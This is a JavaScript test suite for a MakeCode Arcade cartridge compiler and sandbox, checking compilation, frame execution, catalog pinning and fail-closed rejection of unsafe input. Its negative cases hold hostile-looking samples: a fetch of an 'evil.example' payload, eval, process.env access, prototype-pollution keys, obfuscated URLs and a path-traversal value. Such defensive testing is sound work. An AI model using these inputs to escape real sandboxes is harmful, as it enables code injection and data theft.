import test from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { dirname, resolve } from "node:path";
import { fileURLToPath } from "node:url";

import {
  compileCartridgeSource,
  getCartridgeCompilerInfo,
  validateCartridgeArtifact,
} from "../platforms/cartridge-compiler.mjs";
import {
  createMakeCodeArcadeAdapter,
  parseArcadeBundle,
  ARCADE_BUTTON,
  ARCADE_WIDTH,
  ARCADE_HEIGHT,
} from "../platforms/adapters/makecode-arcade.mjs";
import { defaultRegistry } from "../platforms/system-registry.mjs";
import { sha256Hex } from "../platforms/sha256.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
const EXPLORER_ROOT = resolve(HERE, "..");
const REPO_ROOT = resolve(EXPLORER_ROOT, "../..");
const CORE_WASM_PATH = resolve(
  EXPLORER_ROOT,
  "platforms/fixtures/makecode-arcade/core/makecode_arcade_core.wasm",
);
const SPRITE_DASH_PATH = resolve(
  EXPLORER_ROOT,
  "platforms/fixtures/makecode-arcade/sprite_dash.mkcd",
);
const VENDORED_CARTRIDGES_PATH = resolve(EXPLORER_ROOT, "src/vendored-cartridges.json");
const VENDOR_LOCK_PATH = resolve(REPO_ROOT, "pkgs/id/scripts/vendor_lock.json");
const VENDOR_SOURCES_PATH = resolve(REPO_ROOT, "pkgs/id/scripts/vendor_sources.json");
const STARTER_MANIFEST_PATH = resolve(EXPLORER_ROOT, "platforms/starter-cartridges/manifest.json");

const coreWasmBytes = new Uint8Array(readFileSync(CORE_WASM_PATH));
const spriteDashBytes = new Uint8Array(readFileSync(SPRITE_DASH_PATH));

const SHA40_RE = /^[0-9a-f]{40}$/;
const SHA64_RE = /^[0-9a-f]{64}$/;
const FORBIDDEN_REF_RE = /\/(?:tree|blob)\/(?:main|master)(?:\/|$)|\/refs\/(?:heads|tags)\//i;

function stepFrames(adapter, buttons, count) {
  adapter.setInput({ buttons });
  let last = { ok: true };
  for (let i = 0; i < count; i++) {
    last = adapter.runFrame();
    assert.equal(last.ok, true, `frame ${i + 1} failed: ${last.code || last.reason}`);
  }
  return last;
}

test("Compiler registry & .mkcd/.json backwards compatibility (oracle: cartridge-compiler.mjs makecode-arcade extensions & .mkcd/.json compat)", async () => {
  const info = getCartridgeCompilerInfo("makecode-arcade");
  assert.ok(info, "makecode-arcade compiler info must exist");
  assert.deepEqual(info.acceptedSourceExtensions, [".mkcd", ".ts", ".json"]);

  // 1. Existing .mkcd fixture compiles deterministically and runs identically.
  const r1 = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "sprite_dash.mkcd", bytes: spriteDashBytes }],
  });
  const r2 = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "sprite_dash.mkcd", bytes: spriteDashBytes }],
  });
  assert.equal(r1.ok, true, r1.reason);
  assert.equal(r1.artifactSha256, r2.artifactSha256);
  assert.equal(r1.extension, ".mkcd");
  assert.equal(validateCartridgeArtifact("makecode-arcade", r1.artifactBytes).ok, true);

  // 2. Inline .json id.arcade-bundle/v1 preserves bgColor: 8 and runs in adapter.
  const inlineBundle = {
    schema: "id.arcade-bundle/v1",
    title: "Inline Blue",
    bgColor: 8,
    sprites: {
      dot: { rows: ["7777", "7777", "7777", "7777"] },
    },
    onStart: [
      { op: "scene.bg", color: 8 },
      { op: "sprite.create", id: "hero", sprite: "dot", x: 40, y: 40, kind: "player" },
    ],
    onUpdate: [{ op: "scene.bg", color: 8 }],
  };
  const jr = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "game.json", content: JSON.stringify(inlineBundle) }],
  });
  assert.equal(jr.ok, true, jr.reason);
  const parsed = parseArcadeBundle(jr.artifactBytes);
  assert.equal(parsed.ok, true, parsed.reason);
  assert.equal(parsed.bgColor, 8);

  const adapter = createMakeCodeArcadeAdapter({ coreWasmBytes });
  const loadRes = adapter.load(jr.artifactBytes);
  assert.equal(loadRes.ok, true, loadRes.reason);
  stepFrames(adapter, 0, 1);
  const fb = adapter.getFrame();
  assert.equal(fb.width, ARCADE_WIDTH);
  assert.equal(fb.height, ARCADE_HEIGHT);
  // Palette index 8 is #003fad -> [0x00, 0x3f, 0xad, 0xff]
  const off = (10 * ARCADE_WIDTH + 10) * 4;
  assert.deepEqual(Array.from(fb.rgba.slice(off, off + 4)), [0x00, 0x3f, 0xad, 0xff]);
});

test("End-to-end PXT-TS main.ts compilation & live execution in makecode-arcade.mjs (oracle: id.arcade-bundle/v1 live adapter run)", async () => {
  const mainTs = `
// title: Coin Runner
scene.setBackgroundColor(8)
let ticks = 0
info.setScore(0)
info.setLife(3)
let player = sprites.create(img\`
    . 7 7 7 7 7 7 .
    7 7 7 7 7 7 7 7
    7 7 1 7 7 1 7 7
    7 7 7 7 7 7 7 7
    7 7 7 7 7 7 7 7
    7 7 7 7 7 7 7 7
    7 7 7 7 7 7 7 7
    . 7 7 7 7 7 7 .
\`, SpriteKind.Player)
player.setPosition(20, 56)
player.setStayInScreen(true)
controller.moveSprite(player, 120, 120)

let coin = sprites.create(img\`
    . 5 5 5 5 .
    5 5 1 5 5 5
    5 5 5 5 5 5
    5 5 5 5 5 5
    . 5 5 5 5 .
\`, SpriteKind.Food)
coin.setPosition(32, 57)

sprites.onOverlap(SpriteKind.Player, SpriteKind.Food, function (s, other) {
    info.changeScoreBy(10)
    other.setPosition(100, 90)
    music.playTone(523, 80)
})

game.onUpdate(function () {
    ticks += 1
})

game.onUpdateInterval(200, function () {
    ticks += 10
})
`;

  const r1 = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: mainTs }],
  });
  const r2 = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: mainTs }],
  });
  assert.equal(r1.ok, true, r1.reason);
  assert.equal(r1.artifactSha256, r2.artifactSha256);
  assert.equal(r1.artifactSha256, sha256Hex(r1.artifactBytes));

  const parsed = parseArcadeBundle(r1.artifactBytes);
  assert.equal(parsed.ok, true, parsed.reason);
  assert.equal(parsed.title, "Coin Runner");
  assert.equal(parsed.bgColor, 8);

  const adapter = createMakeCodeArcadeAdapter({ coreWasmBytes });
  const loaded = adapter.load(r1.artifactBytes);
  assert.equal(loaded.ok, true, loaded.reason);

  // Frame 1 with no buttons
  stepFrames(adapter, 0, 1);
  const fb1 = adapter.getFrame();
  const bgOff = (10 * ARCADE_WIDTH + 10) * 4;
  assert.deepEqual(Array.from(fb1.rgba.slice(bgOff, bgOff + 4)), [0x00, 0x3f, 0xad, 0xff]);
  const gs1 = adapter.getGameState();
  const diag1 = adapter.getDiagnostics();
  assert.equal(gs1.entities.length, 2);
  assert.equal(gs1.score, 0);
  assert.equal(gs1.vars.__life, 3);
  assert.equal(diag1.halted, false);
  assert.equal(diag1.lastErrorCode, null);

  // Press RIGHT for 3 frames -> player (x=20, w=8, dx=4/frame) reaches x=32 and overlaps coin (x=32)
  stepFrames(adapter, ARCADE_BUTTON.RIGHT, 3);
  const gs2 = adapter.getGameState();
  const diag2 = adapter.getDiagnostics();
  assert.equal(diag2.halted, false);
  assert.equal(diag2.lastErrorCode, null);
  assert.ok(gs2.score >= 10, `expected score >= 10 after coin pickup, got ${gs2.score}`);
  const coinEnt = gs2.entities.find((e) => e.id === "coin");
  assert.ok(coinEnt, "coin entity must exist");
  assert.equal(coinEnt.x, 100);
  assert.equal(coinEnt.y, 90);
  const audio = adapter.getAudioEvents();
  assert.ok(audio.length >= 1, "expected at least 1 audio event from music.playTone");
  assert.equal(audio[0].freq, 523);
});

test("Multi-file pxt.json + images.g.ts + main.ts project compilation (oracle: MakeCode Arcade pxt.json project bundle)", async () => {
  const pxtJson = JSON.stringify({
    name: "Shark Escape",
    description: "Dodge and score",
    dependencies: { device: "*" },
    files: ["main.ts", "images.g.ts"],
    supportedTargets: ["arcade"],
    preferredEditor: "tsprj",
  });
  const imagesGTs = `
namespace myImages {
    helpers._registerFactory("image", function(name: string) {
        switch(helpers.stringTrim(name)) {
            case "Hero":
            case "image1":
                return img\`
                    . . 2 2 2 2 . .
                    . 2 2 2 2 2 2 .
                    2 2 1 2 2 1 2 2
                    2 2 2 2 2 2 2 2
                    . 2 2 2 2 2 2 .
                    . . 2 2 2 2 . .
                \`
        }
        return null
    })
}
`;
  const mainTs = `
scene.setBackgroundColor(9)
let hero = sprites.create(assets.image\`Hero\`, SpriteKind.Player)
hero.setStayInScreen(true)
info.setLife(3)
controller.A.onEvent(ControllerButtonEvent.Pressed, function () {
    info.changeScoreBy(5)
    info.changeLifeBy(-1)
    music.baDing.play()
})
`;

  const files = [
    { path: "pxt.json", content: pxtJson },
    { path: "images.g.ts", content: imagesGTs },
    { path: "main.ts", content: mainTs },
  ];

  // Auto entry (even though images.g.ts sorts before main.ts!), explicit pxt.json, explicit main.ts
  const rAuto = await compileCartridgeSource({ systemId: "makecode-arcade", files });
  const rPxt = await compileCartridgeSource({ systemId: "makecode-arcade", files, entry: "pxt.json" });
  const rMain = await compileCartridgeSource({ systemId: "makecode-arcade", files, entry: "main.ts" });

  assert.equal(rAuto.ok, true, rAuto.reason);
  assert.equal(rPxt.ok, true, rPxt.reason);
  assert.equal(rMain.ok, true, rMain.reason);
  assert.equal(rAuto.artifactSha256, rPxt.artifactSha256);
  assert.equal(rAuto.artifactSha256, rMain.artifactSha256);

  const parsed = parseArcadeBundle(rAuto.artifactBytes);
  assert.equal(parsed.ok, true, parsed.reason);
  assert.equal(parsed.title, "Shark Escape");

  // Confirm Hero sprite art came from images.g.ts (6 rows tall with color '2', not 8x8 fallback!)
  const bundleObj = JSON.parse(new TextDecoder().decode(rAuto.artifactBytes));
  const spriteVals = Object.values(bundleObj.sprites);
  assert.equal(spriteVals.length, 1);
  assert.equal(spriteVals[0].rows.length, 6);
  assert.equal(spriteVals[0].rows[0], "..2222..");

  // Step 10 frames with A pressed: score increases once on edge, life decrements to 2, no halt
  const adapter = createMakeCodeArcadeAdapter({ coreWasmBytes });
  assert.equal(adapter.load(rAuto.artifactBytes).ok, true);
  stepFrames(adapter, 0, 1);
  stepFrames(adapter, ARCADE_BUTTON.A, 10);
  const gs = adapter.getGameState();
  const diag = adapter.getDiagnostics();
  assert.equal(diag.halted, false);
  assert.equal(diag.lastErrorCode, null);
  assert.equal(gs.score, 5);
  assert.equal(gs.vars.__life, 2);
});

test("Real-world PXT-TS idioms & fallback asset synthesis (oracle: vendored MakeCode Arcade repos compatibility)", async () => {
  const realWorldTs = `
namespace SpriteKind {
    export const Shark = SpriteKind.create()
}
scene.setBackgroundColor(6)
let diver = sprites.create(assets.image\`UnknownDiver\`, SpriteKind.Player)
diver.setPosition(40, 60)
diver.setStayInScreen(true)
diver.setBounceOnWall(true)
controller.moveSprite(diver, 90, 90)
info.setLife(2)

let pearl = sprites.create(assets.image\`UnknownPearl\`, SpriteKind.Food)
pearl.setPosition(120, 60)

game.onUpdateInterval(300, function () {
    let shark = sprites.createProjectileFromSide(assets.image\`Shark\`, -60, 0)
    shark.setKind(SpriteKind.Shark)
    shark.y = randint(10, 100)
})

sprites.onOverlap(SpriteKind.Player, SpriteKind.Food, function (sprite, otherSprite) {
    info.changeScoreBy(1)
    otherSprite.setPosition(randint(10, 140), randint(10, 100))
    if (info.score() >= 5) {
        sprite.say("Great!")
    }
})

sprites.onOverlap(SpriteKind.Player, SpriteKind.Shark, function (sprite, otherSprite) {
    otherSprite.destroy()
    info.changeLifeBy(-1)
})

info.onLifeZero(function () {
    game.over(false)
})

forever(function () {
    let pulse = randint(1, 10)
    if (pulse == 5) {
        diver.setVelocity(0, 0)
    }
})
`;

  const res = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: realWorldTs }],
  });
  assert.equal(res.ok, true, res.reason);
  const parsed = parseArcadeBundle(res.artifactBytes);
  assert.equal(parsed.ok, true, parsed.reason);

  const adapter = createMakeCodeArcadeAdapter({ coreWasmBytes });
  assert.equal(adapter.load(res.artifactBytes).ok, true);
  stepFrames(adapter, ARCADE_BUTTON.RIGHT, 30);
  const diag = adapter.getDiagnostics();
  assert.equal(diag.halted, false);
  assert.equal(diag.lastErrorCode, null);
});

test("Fail-closed PXT-TS diagnostics & sandbox hygiene (oracle: offline sandbox & compile_error policy)", async () => {
  const invalidCases = [
    {
      label: "empty main.ts",
      files: [{ path: "main.ts", content: "   \n  // only a comment\n" }],
    },
    {
      label: "unclosed brace",
      files: [{ path: "main.ts", content: "game.onUpdate(function () {\n  info.changeScoreBy(1)\n" }],
    },
    {
      label: "unclosed template backtick",
      files: [{ path: "main.ts", content: "let s = sprites.create(img`\n. 7 7 .\n, SpriteKind.Player)" }],
    },
    {
      label: "pxt.json without companion ts",
      files: [{ path: "pxt.json", content: JSON.stringify({ name: "Orphan", files: ["main.ts"], supportedTargets: ["arcade"] }) }],
    },
    {
      label: "forbidden fetch call",
      files: [{ path: "main.ts", content: 'fetch("https://evil.example/payload")\ninfo.setScore(1)\n' }],
    },
    {
      label: "forbidden eval call",
      files: [{ path: "main.ts", content: 'eval("1 + 1")\ninfo.setScore(1)\n' }],
    },
  ];

  for (const tc of invalidCases) {
    const res = await compileCartridgeSource({ systemId: "makecode-arcade", files: tc.files });
    assert.equal(res.ok, false, `expected failure for ${tc.label}`);
    assert.equal(res.code, "compile_error", `expected compile_error for ${tc.label}, got ${res.code}`);
  }

  // Comments containing license URLs must NOT cause false rejection and must NOT leak URLs into .mkcd bytes!
  const withLicenseHeader = `
// MIT License — https://opensource.org/licenses/MIT
/* Copyright (c) 2026 Contributor — https://github.com/example/game */
scene.setBackgroundColor(7)
info.setScore(42)
`;
  const okRes = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: withLicenseHeader }],
  });
  assert.equal(okRes.ok, true, okRes.reason);
  const compiledText = new TextDecoder().decode(okRes.artifactBytes);
  assert.equal(compiledText.includes("https://"), false, "comment URL must not leak into .mkcd bytes");
  assert.equal(parseArcadeBundle(okRes.artifactBytes).ok, true);
});

test("src/vendored-cartridges.json matches vendor_lock.json & starter-cartridges/manifest.json across all 25/25 VMs (oracle: F11/F12 25-VM vendor catalog bridge)", () => {
  const vendored = JSON.parse(readFileSync(VENDORED_CARTRIDGES_PATH, "utf-8"));
  const lock = JSON.parse(readFileSync(VENDOR_LOCK_PATH, "utf-8"));
  const sourcesDoc = JSON.parse(readFileSync(VENDOR_SOURCES_PATH, "utf-8"));
  const starterManifest = JSON.parse(readFileSync(STARTER_MANIFEST_PATH, "utf-8"));
  const sourcesById = new Map(sourcesDoc.sources.map((s) => [s.id, s]));
  const builtinSystems = defaultRegistry.list().map((s) => s.systemId);

  assert.equal(starterManifest.schema, "id.starter-cartridges/v1");
  assert.ok(Array.isArray(starterManifest.cartridges) && starterManifest.cartridges.length > 0);
  const starterById = new Map(starterManifest.cartridges.map((c) => [c.cartridgeId, c]));
  assert.equal(
    starterById.size,
    starterManifest.cartridges.length,
    "starter-cartridges/manifest.json contains duplicate cartridgeId",
  );

  assert.equal(builtinSystems.length, 25);
  assert.equal(vendored.schema, "id.vendored-cartridges/v1");
  assert.equal(vendored.vmCount, 25);
  for (const sysId of builtinSystems) {
    assert.ok(
      Number.isInteger(vendored.countsBySystem[sysId]) && vendored.countsBySystem[sysId] >= 1,
      `expected >= 1 vendored cartridge for system '${sysId}', got ${vendored.countsBySystem[sysId]}`,
    );
  }

  let lockCartTotal = 0;
  for (const rec of Object.values(lock.sources)) {
    if (rec.kind === "vm") continue;
    lockCartTotal += (rec.cartridges || []).length;
  }
  assert.equal(vendored.totalCartridges, vendored.cartridges.length);
  const duplicateSourcesTotal = vendored.cartridges.reduce(
    (sum, entry) => sum + (Array.isArray(entry.duplicateSources) ? entry.duplicateSources.length : 0),
    0,
  );
  assert.equal(
    vendored.cartridges.length + duplicateSourcesTotal,
    lockCartTotal + starterManifest.cartridges.length,
    `expected unique (${vendored.cartridges.length}) + duplicateSources (${duplicateSourcesTotal}) to equal locked (${lockCartTotal}) + starters (${starterManifest.cartridges.length})`,
  );
  assert.ok(vendored.totalCartridges >= 1300, `expected >= 1300 vendored cartridges, got ${vendored.totalCartridges}`);

  const seenIds = new Set();
  const seenSystemSha = new Set();
  const seenStarterIds = new Set();
  for (const entry of vendored.cartridges) {
    assert.equal(seenIds.has(entry.cartridgeId), false, `duplicate cartridgeId '${entry.cartridgeId}'`);
    seenIds.add(entry.cartridgeId);
    const sysShaKey = `${entry.systemId}:${entry.sha256}`;
    assert.equal(seenSystemSha.has(sysShaKey), false, `duplicate (systemId, sha256) '${sysShaKey}'`);
    seenSystemSha.add(sysShaKey);

    assert.ok(typeof entry.title === "string" && entry.title.trim().length > 0, `${entry.cartridgeId} missing title`);
    assert.ok(typeof entry.spdx === "string" && entry.spdx.trim().length > 0, `${entry.cartridgeId} missing spdx`);

    const expectedStarterSourceId = `first-party-${entry.systemId}-starters`;
    if (entry.sourceId.startsWith("first-party-")) {
      assert.equal(
        entry.sourceId,
        expectedStarterSourceId,
        `${entry.cartridgeId} unexpected first-party sourceId '${entry.sourceId}' (expected '${expectedStarterSourceId}')`,
      );
      const starter = starterById.get(entry.cartridgeId);
      assert.ok(starter, `${entry.cartridgeId} missing from platforms/starter-cartridges/manifest.json`);
      assert.equal(entry.systemId, starter.systemId, `${entry.cartridgeId} systemId mismatch with starter manifest`);
      assert.equal(entry.sha256, starter.sha256, `${entry.cartridgeId} sha256 mismatch with starter manifest`);
      assert.equal(entry.sizeBytes, starter.sizeBytes, `${entry.cartridgeId} sizeBytes mismatch with starter manifest`);
      assert.equal(entry.relPath, starter.relPath, `${entry.cartridgeId} relPath mismatch with starter manifest`);
      assert.equal(entry.spdx, "MIT OR Apache-2.0", `${entry.cartridgeId} starter must be MIT OR Apache-2.0`);
      assert.equal(entry.licenseFile, starter.licenseFile || starterManifest.licenseFile || "LICENSE-MIT");
      assert.equal(entry.mirrored, true, `${entry.cartridgeId} starter must be marked mirrored: true`);
      assert.equal(entry.upstreamRevision, entry.vendorRevision, `${entry.cartridgeId} starter revisions must match`);
      assert.equal(
        entry.licenseUrl,
        `https://github.com/developing-today/code/blob/${entry.upstreamRevision}/${entry.licenseFile}`,
        `${entry.cartridgeId} starter licenseUrl must be commit-pinned to repo licenseFile`,
      );
      seenStarterIds.add(entry.cartridgeId);
    } else {
      assert.ok(sourcesById.has(entry.sourceId), `${entry.cartridgeId} unknown sourceId '${entry.sourceId}'`);
      assert.equal(entry.licenseFile, sourcesById.get(entry.sourceId).licenseFile);
    }

    assert.ok(typeof entry.relPath === "string" && entry.relPath.length > 0);
    assert.equal(typeof entry.ext, "string");
    assert.match(entry.sha256, SHA64_RE);
    assert.match(entry.upstreamRevision, SHA40_RE);
    assert.match(entry.vendorRevision, SHA40_RE);
    assert.equal(FORBIDDEN_REF_RE.test(entry.upstreamUrl), false, `branch/tag ref in ${entry.upstreamUrl}`);
    assert.equal(FORBIDDEN_REF_RE.test(entry.vendorUrl), false, `branch/tag ref in ${entry.vendorUrl}`);
    assert.ok(entry.upstreamUrl.includes(`/${entry.upstreamRevision}/`), `${entry.cartridgeId} upstreamUrl not SHA-pinned`);
    assert.ok(entry.vendorUrl.includes(`/${entry.vendorRevision}/`), `${entry.cartridgeId} vendorUrl not SHA-pinned`);
    assert.ok(
      typeof entry.licenseUrl === "string" && entry.licenseUrl.startsWith("https://"),
      `${entry.cartridgeId} missing licenseUrl`,
    );
    assert.equal(FORBIDDEN_REF_RE.test(entry.licenseUrl), false, `branch/tag ref in ${entry.licenseUrl}`);
    assert.ok(
      entry.licenseUrl.includes(`/blob/${entry.upstreamRevision}/`),
      `${entry.cartridgeId} licenseUrl not SHA-pinned to upstreamRevision`,
    );
    assert.ok(
      entry.licenseUrl.endsWith(`/${entry.licenseFile}`),
      `${entry.cartridgeId} licenseUrl must end with /${entry.licenseFile}`,
    );
  }
  assert.equal(
    seenStarterIds.size,
    starterManifest.cartridges.length,
    `expected all ${starterManifest.cartridges.length} starter cartridges in vendored-cartridges.json, found ${seenStarterIds.size}`,
  );
});

test("catalog.py --check & strict #3352 CLI enforcement (oracle: catalog.py drift & CLI contract)", () => {
  const okRun = spawnSync("python3", ["-I", "catalog.py", "--check"], {
    cwd: EXPLORER_ROOT,
    encoding: "utf-8",
  });
  assert.equal(okRun.status, 0, `catalog.py --check failed: ${okRun.stderr}`);
  assert.match(okRun.stdout, /Found \d+ ID apps/);

  const badArgSets = [
    ["--write-vendored-cartridges", "--dt-repo-url", "https://example.com/a/b"],
    ["--write", "--write-vendored-cartridges"],
    ["--bogus-flag"],
  ];
  for (const args of badArgSets) {
    const res = spawnSync("python3", ["-I", "catalog.py", ...args], {
      cwd: EXPLORER_ROOT,
      encoding: "utf-8",
    });
    assert.notEqual(res.status, 0, `expected non-zero exit for args ${JSON.stringify(args)}`);
  }
});

test("Fail-closed validation of tampered vendored-cartridges.json (oracle: catalog.py validate_vendored_cartridges_index)", () => {
  const pyCheck = `
import copy, json, sys
from pathlib import Path
sys.path.insert(0, str(Path.cwd()))
import catalog

doc = json.loads(Path("src/vendored-cartridges.json").read_text(encoding="utf-8"))
catalog.validate_vendored_cartridges_index(doc)

def assert_rejects(label, mutator):
    bad = copy.deepcopy(doc)
    mutator(bad)
    try:
        catalog.validate_vendored_cartridges_index(bad)
    except ValueError:
        return
    raise AssertionError(f"expected ValueError for tampered case: {label}")

# 1. Duplicate cartridgeId
assert_rejects("duplicate cartridgeId", lambda d: (
    d["cartridges"].append(copy.deepcopy(d["cartridges"][0])),
    d.__setitem__("totalCartridges", len(d["cartridges"])),
))
# 2. Branch-pinned upstreamUrl
assert_rejects("branch-pinned upstreamUrl", lambda d: d["cartridges"][0].__setitem__(
    "upstreamUrl", "https://github.com/org/repo/blob/main/game.ch8"
))
# 3. Disallowed SPDX
assert_rejects("disallowed SPDX GPL-3.0-only", lambda d: d["cartridges"][0].__setitem__(
    "spdx", "GPL-3.0-only"
))
# 4. Mismatched totalCartridges
assert_rejects("mismatched totalCartridges", lambda d: d.__setitem__(
    "totalCartridges", d["totalCartridges"] + 1
))
# 5. Invalid sha256
assert_rejects("invalid sha256", lambda d: d["cartridges"][0].__setitem__(
    "sha256", "not-a-valid-sha256"
))
# 6. Path-traversal licenseFile
assert_rejects("path-traversal licenseFile", lambda d: d["cartridges"][0].__setitem__(
    "licenseFile", "../LICENSE"
))
# 7. countsBySystem bool/float coercion (1-cartridge system or mutated single-cartridge doc)
single = copy.deepcopy(doc)
single["cartridges"] = [copy.deepcopy(doc["cartridges"][0])]
cid0 = single["cartridges"][0]["systemId"]
single["totalCartridges"] = 1
single["vmCount"] = 1
single["countsBySystem"] = {cid0: 1}
catalog.validate_vendored_cartridges_index(single)

for label, bad_val in (("countsBySystem bool True", True), ("countsBySystem float 1.0", 1.0)):
    bad_single = copy.deepcopy(single)
    bad_single["countsBySystem"] = {cid0: bad_val}
    try:
        catalog.validate_vendored_cartridges_index(bad_single)
    except ValueError:
        pass
    else:
        raise AssertionError(f"expected ValueError for tampered case: {label}")

print("ALL_TAMPER_CASES_REJECTED")
`;
  const res = spawnSync("python3", ["-I", "-c", pyCheck], {
    cwd: EXPLORER_ROOT,
    encoding: "utf-8",
  });
  assert.equal(res.status, 0, `tamper check failed: ${res.stderr}`);
  assert.match(res.stdout, /ALL_TAMPER_CASES_REJECTED/);
});

test("MakeCode Arcade sandbox-hygiene parity between compiler, validator, and parseArcadeBundle (oracle: makecode-arcade.mjs preflightJsonScan & hasForbiddenUrl/Token)", async () => {
  // 1. Dangerous keys, host tokens, zero-width chars, spaced URLs, and single-pass collapse strings
  // in pxt.json name, // title:, s.say(...), and string vars must sanitize into adapter-valid bundles!
  const sanitizedCases = [
    {
      label: "pxt.json name=__proto__",
      files: [
        { path: "pxt.json", content: JSON.stringify({ name: "__proto__", files: ["main.ts"] }) },
        { path: "main.ts", content: "info.setScore(1)\n" },
      ],
    },
    {
      label: "pxt.json name=constructor",
      files: [
        { path: "pxt.json", content: JSON.stringify({ name: "constructor", files: ["main.ts"] }) },
        { path: "main.ts", content: "info.setScore(1)\n" },
      ],
    },
    {
      label: "pxt.json name=prototype",
      files: [
        { path: "pxt.json", content: JSON.stringify({ name: "prototype", files: ["main.ts"] }) },
        { path: "main.ts", content: "info.setScore(1)\n" },
      ],
    },
    {
      label: "pxt.json name=hthttps:tps://x (single-pass collapse)",
      files: [
        { path: "pxt.json", content: JSON.stringify({ name: "hthttps:tps://x", files: ["main.ts"] }) },
        { path: "main.ts", content: "info.setScore(1)\n" },
      ],
    },
    {
      label: "pxt.json name=window.open",
      files: [
        { path: "pxt.json", content: JSON.stringify({ name: "window.open", files: ["main.ts"] }) },
        { path: "main.ts", content: "info.setScore(1)\n" },
      ],
    },
    {
      label: "// title: __proto__",
      files: [{ path: "main.ts", content: "// title: __proto__\ninfo.setScore(2)\n" }],
    },
    {
      label: "s.say & string vars with dangerous keys, host tokens, zero-width & spaced URLs",
      files: [
        {
          path: "main.ts",
          content: [
            'let s = sprites.create(img`77\n77`, SpriteKind.Player)',
            's.say("__proto__")',
            's.say("constructor")',
            's.say("prototype")',
            's.say("window.x")',
            's.say("document[0]")',
            's.say("process.env")',
            's.say("h t t p s : //x")',
            's.say("ht\\u200btps://x")'.replace("\\u200b", "\u200b"),
            's.say("ev\\u200bal(1)")'.replace("\\u200b", "\u200b"),
            's.say("hthttps:tps://evil.com")',
            'let m1 = "__proto__"',
            'let m2 = "window.alert"',
            'let m3 = "ht tps://evil.com"',
            'info.setScore(7)',
          ].join("\n"),
        },
      ],
    },
  ];

  for (const tc of sanitizedCases) {
    const res = await compileCartridgeSource({ systemId: "makecode-arcade", files: tc.files });
    assert.equal(res.ok, true, `${tc.label}: compile failed: ${res.reason}`);
    const parsed = parseArcadeBundle(res.artifactBytes);
    assert.equal(parsed.ok, true, `${tc.label}: parseArcadeBundle rejected compiled output: ${parsed.code} ${parsed.reason}`);
    const adapter = createMakeCodeArcadeAdapter({ coreWasmBytes });
    assert.equal(adapter.load(res.artifactBytes).ok, true, `${tc.label}: adapter.load failed`);
    stepFrames(adapter, 0, 2);
    const diag = adapter.getDiagnostics();
    assert.equal(diag.halted, false, `${tc.label}: WASM halted with ${diag.lastErrorCode}`);
  }

  // 2. Raw .mkcd with embedded URL or forbidden top-level key must be rejected fail-closed.
  const badMkcdUrl = JSON.stringify({
    schema: "id.arcade-bundle/v1",
    title: "https://evil.com",
    sprites: {},
    onStart: [],
    onUpdate: [],
  });
  const rBadUrl = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "bad.mkcd", content: badMkcdUrl }],
  });
  assert.equal(rBadUrl.ok, false, "raw .mkcd with https:// title must fail closed");
  assert.equal(validateCartridgeArtifact("makecode-arcade", new TextEncoder().encode(badMkcdUrl)).ok, false);

  const badMkcdExt = JSON.stringify({
    schema: "id.arcade-bundle/v1",
    title: "Safe",
    extensions: ["github:evil/ext"],
    sprites: {},
    onStart: [],
    onUpdate: [],
  });
  const rBadExt = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "ext.mkcd", content: badMkcdExt }],
  });
  assert.equal(rBadExt.ok, false, "raw .mkcd with forbidden top-level key extensions must fail closed");

  // 3. validateCartridgeArtifact must reject raw .mkcd with expr depth > 24 or invalid sprite rows.
  let deepNot = { var: "a" };
  for (let i = 0; i < 25; i++) deepNot = { not: deepNot };
  const badExprDepthMkcd = new TextEncoder().encode(
    JSON.stringify({
      schema: "id.arcade-bundle/v1",
      title: "Deep Expr",
      sprites: {},
      onStart: [{ op: "set", name: "x", value: deepNot }],
      onUpdate: [],
    }),
  );
  const vExpr = validateCartridgeArtifact("makecode-arcade", badExprDepthMkcd);
  assert.equal(vExpr.ok, false, "validateCartridgeArtifact must reject expr depth > 24");
  assert.equal(vExpr.code, "expr_depth_exceeded");
});

test("Direct forbidden host calls & bounded parser/lowerer recursion depth (oracle: offline sandbox & ARCADE_MAX_DEPTH/EXPR_DEPTH)", async () => {
  // Direct Function(...) and process.exit(1) / process["env"] must fail closed.
  const hostCalls = [
    { label: "direct Function()", content: 'Function("return 1")\ninfo.setScore(1)\n' },
    { label: "process.exit(1)", content: "process.exit(1)\ninfo.setScore(1)\n" },
    { label: 'process["env"]', content: 'let e = process["env"]\ninfo.setScore(1)\n' },
  ];
  for (const tc of hostCalls) {
    const res = await compileCartridgeSource({
      systemId: "makecode-arcade",
      files: [{ path: "main.ts", content: tc.content }],
    });
    assert.equal(res.ok, false, `expected failure for ${tc.label}`);
    assert.equal(res.code, "compile_error", `expected compile_error for ${tc.label}, got ${res.code}`);
  }

  // Harmless local identifier `let process = 5` remains allowed and sanitized to v_process.
  const localProc = await compileCartridgeSource({
    systemId: "makecode-arcade",
    files: [{ path: "main.ts", content: "let process = 5\ninfo.setScore(process)\n" }],
  });
  assert.equal(localProc.ok, true, localProc.reason);
  assert.equal(parseArcadeBundle(localProc.artifactBytes).ok, true);

  // Excessive parser & lowerer nesting must fail cleanly with compile_error (no stack overflow, no invalid bundle).
  const deepCases = [
    { label: "5000 balanced parens", content: `let x = ${"(".repeat(5000)}1${")".repeat(5000)}\n` },
    { label: "5000 unclosed parens", content: `let x = ${"(".repeat(5000)}1\n` },
    { label: "5000 balanced braces", content: `${"{".repeat(5000)}info.setScore(1)${"}".repeat(5000)}\n` },
    { label: "18 nested binary ops", content: `let a = 1\nlet x = ${Array(19).fill("a").join(" + ")}\n` },
    { label: "40 nested binary ops", content: `let a = 1\nlet x = ${Array(41).fill("a").join(" + ")}\n` },
    { label: "26 nested unary !", content: `let a = true\nlet x = ${"!".repeat(26)}a\n` },
    { label: "20 nested if blocks", content: `${"if (true) { ".repeat(20)}info.setScore(1)${" }".repeat(20)}\n` },
  ];
